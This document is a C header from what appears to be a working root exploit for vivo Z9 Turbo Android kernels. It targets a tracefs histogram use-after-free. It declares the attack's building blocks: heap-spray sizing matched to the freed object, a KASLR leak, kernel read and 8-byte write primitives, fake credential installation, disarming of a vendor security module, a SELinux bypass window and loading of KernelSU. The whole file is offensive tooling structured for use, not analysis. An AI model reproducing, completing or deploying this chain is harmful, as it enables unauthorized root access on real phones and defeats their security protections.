/*
 * CVE-2026-99235 - tracefs hist field-var UAF -> 8-byte kernel write.
 *
 * Native backend for the Z9 Turbo family (vivo V2352A / V2352GA, PD2352):
 * kernels 6.1.57 / 6.1.124 / 6.1.145, one profile each.
 * SELinux Enforcing, entered as u:r:shell:s0 uid 2000.
 *
 * Structure follows wacom-native / timer-native: one small header, one
 * target-<release>.h, one binary per profile, and a single UAF write path
 * every caller shares.
 *
 * Modes
 *   probe   read-only readiness check
 *   leak    KASLR slide only (kmem ring, no UAF)
 *   write   UAF bootstrap: one verified write (ok_to_free_tracepoints = 0)
 *   run     full chain: worker cred patch, vr.ko disarm, selinux window,
 *           manager's ksud late-load
 *   wait    internal: the exec child
 *   build   print the build tag and profile
 */
#ifndef HISTOGRAM_NATIVE_H
#define HISTOGRAM_NATIVE_H

#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TRACE "/sys/kernel/tracing"
#define POW   TRACE "/events/power/suspend_resume/trigger"
#define RSS   TRACE "/events/kmem/rss_stat/trigger"
#define SYN   TRACE "/synthetic_events"
#define TRACEF TRACE "/trace"
#define ENABLE TRACE "/events/kmem/rss_stat/enable"
#define TON   TRACE "/tracing_on"

/* Per-build target values; build.cmd selects target-<release>.h. */
#include "target.h"

#define CAPFULL 0x1ffffffffffULL

/* The synthetic event used by the UAF's onmatch action. */
#define CVE_SYNTH "cc_99235 int val"
/* The synthetic event used by the 9-field kernel read primitive. */
#define KR_SYNTH "hbv"
#define KR_FIELDS 9

/* AF_UNIX SOCK_DGRAM payload: 1600 B lands in kmalloc-2048 (same slot as
 * sizeof(struct hist_trigger_data) = 2024 B). */
#define PAYLOAD_LEN 1600UL

/* Fake credential embedded in the first cred write's payload (0x400..0x4AF,
 * the unused gap between the fake ftrace_event_field and the strings). */
#define CRED_OFF 0x400UL
#define CRED_IMAGE_LEN 0xB0U

/* Hold-and-capture reclaim (ported from the 5.15.197 engine). */
#define CAPTURE_MAX_CHILDREN 8
#define CAPTURE_PARENT_PAIRS 4
#define CAPTURE_PER_CPU_TOPUP 64
#define CAPTURE_QHI_DEFAULT 384
#define CAPTURE_BUDGET_MS 3000

/* kmem ring cred/task allocation sizes (live diag + BTF cred size 0xB0). */
#define CRED_REQ_SIZE 0xb8ULL
#define CRED_ALLOC_SIZE 0xc0ULL

/* KASLR sanity: 2 MiB aligned, slide below 256 GiB (observed 0x1b..0x2f_...). */
#define KASLR_ALIGN 0x200000ULL
#define KASLR_MAX_SLIDE 0x4000000000ULL

/* Supplied by the app launcher (Shizuku) or the ADB runner; both variables
 * are set by TimerZ9Turbo-src.  HISTOGRAM_COMPLETION_PATH is our own name. */
extern const char *g_completion_path;
extern int g_run_finished;
extern int g_verbose;
extern unsigned long long g_slide;
void finish_run(void);

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552
struct child_report {
    int magic;
    int uid, euid;
};

/* Result of verifying the target after a fire. */
#define VERIFY_EXACT    0   /* 8 bytes equal V */
#define VERIFY_LOW_BYTE 1   /* low byte equal V's low byte (ok_to_free, selinux) */
#define VERIFY_TAG_A    2   /* task+0x00: thread_info.flags tag byte 6 cleared */
#define VERIFY_TAG_B    3   /* task+0x28: thread_info padding tag byte 4 cleared */

int now_ms(void);
void wlog(const char *fmt, ...);
int wr_file(const char *path, const char *data);
int wr_file_trunc(const char *path, const char *data);
int rd_file(const char *path, char *out, size_t cap);
long rd_num(const char *path);
unsigned u32le(const unsigned char *b, size_t o);
unsigned long long u64le(const unsigned char *b, size_t o);

static inline void pin_cpu(int cpu)
{
    cpu_set_t s;

    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    (void)sched_setaffinity(0, sizeof(s), &s);
}

static inline int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/* Data-region bounds are LINK-TIME addresses, so the runtime target has the
 * slide removed before the comparison. */
static inline int is_writable(unsigned long long runtime, unsigned long long slide)
{
#if defined(TARGET_BOUNDS)
    unsigned long long link = runtime - slide;

    return link >= TARGET_BOUNDS_LO && link < TARGET_BOUNDS_HI;
#else
    (void)runtime;
    (void)slide;
    return 1;
#endif
}

/* State shared between the parent and the forked write children. */
struct cve_shared {
    unsigned long long fp;          /* power event_file (stable per boot) */
    unsigned long long last_pay;    /* last successful write's H1 slot */
    int kfast_ready;
    int kfast_parent_tid;
};
struct cve_shared *cve_shared(void);
void cve_shared_init(void);

/* trace.c */
void ring_grow(int kb);
void ring_restore(void);
int trace_enable(void);
void trace_disable_kmem(void);
void trace_reset(void);
void trace_start(void);
void trace_stop(void);
long trace_read_cpu(int cpu, unsigned char *buf, size_t cap);

int leak_slide(unsigned long long *slide_out, unsigned long long *cred_out);
int parse_kmem_leak(const unsigned char *b, size_t n, unsigned int pid,
                    unsigned long long *slide_out, unsigned long long *cred_out);

int kread_batch(unsigned long long addr, unsigned char out[KR_FIELDS]);
int kread64(unsigned long long addr, unsigned long long *out);
int kread_bytes(unsigned long long addr, unsigned char *out, int len);
int kread_str(unsigned long long addr, char *out, int len);
int kread_many64(const unsigned long long *addrs, unsigned long long *out, int n);
int kfast_active(void);
int kfast_try_enable(void);
void kread_prepare(void);
void kread_after_fork(void);
void kread_close_fds(void);
void kread_cleanup(void);
void clean_hbv_hist(void);

int pfast_setup(unsigned long long addr);
int pfast_read64(unsigned long long *out);
void pfast_cleanup(void);

/* cve.c - the CVE-2026-99235 UAF write primitive */
int hist_write8(unsigned long long target, unsigned long long value,
                const char *tag, int verify);
int hist_write8_fakecred(unsigned long long target,
                         const unsigned char *cred_img,
                         unsigned long long *pay_out, const char *tag);
int hist_arm_oktf(unsigned long long slide);
int cve_leftover_check(void);
int cve_prepare(void);

/* cred.c */
struct cred_refs {
    unsigned long long security, user, user_ns, ucounts, group;
};
int scan_cred(const unsigned char *b, size_t n, int pid,
              unsigned long long *site_out, unsigned long long *ptr_out);
int scan_task(const unsigned char *b, size_t n, int pid,
              unsigned long long *out);
int discover_cred(int cpu, unsigned char *raw, size_t cap,
                  pid_t *out_pid, int *out_go, int *out_st,
                  unsigned long long *out_cred, unsigned long long *out_task);
int read_cred_refs(unsigned long long cred, struct cred_refs *out);
int install_fake_cred(unsigned long long task, const struct cred_refs *refs);

/* vr.c */
int vr_disarm(unsigned long long task, unsigned long long slide);
void safemode_disable(void);

/* selinux.c */
int selinux_window_store(unsigned long long slide);

/* ksu.c */
int ksu_late_load(void);
int ksu_write_script(void);
void ksu_cleanup(void);

#endif /* HISTOGRAM_NATIVE_H */
